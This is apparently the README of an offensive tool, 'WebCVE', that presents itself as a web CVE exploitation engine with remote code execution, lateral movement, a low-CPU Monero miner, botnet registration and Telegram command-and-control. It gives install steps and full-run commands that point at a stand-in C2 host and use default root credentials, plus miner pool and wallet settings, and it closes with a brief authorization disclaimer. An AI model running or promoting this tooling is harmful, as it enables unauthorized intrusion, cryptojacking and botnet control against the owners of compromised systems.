# WebCVE

Offensive web application CVE exploitation engine — RCE, post-exploitation,
lateral movement, low-CPU crypto miner, Telegram C2.

## Install

    git clone https://github.com/yourusername/webcve.git
    cd webcve
    python3 -m venv venv && source venv/bin/activate
    pip install -r requirements.txt

## Quick start

    python cve_module.py https://target.example

    # with post-exploitation
    python cve_module.py https://target.example --post

    # full run
    python cve_module.py https://target.example --post \
        --ssh-miner 10.0.0.5:root:toor \
        --lateral 10.0.0.0/24 --lateral-creds root:toor \
        --botnet https://c2.attacker.example/register \
        --telegram

## Configure

Edit the constants at the top of `cve_module.py`:

    TELEGRAM_BOT_TOKEN = "..."
    TELEGRAM_USERNAME  = "..."
    TELEGRAM_USERID    = "..."

And in `PostExploitation`:

    MINER_POOL   = "pool.supportxmr.com:3333"
    MINER_WALLET = "YOUR_XMR_WALLET_HERE"

## Legal

See `docs/DISCLAIMER.md`. Use only on systems you are authorized to test.
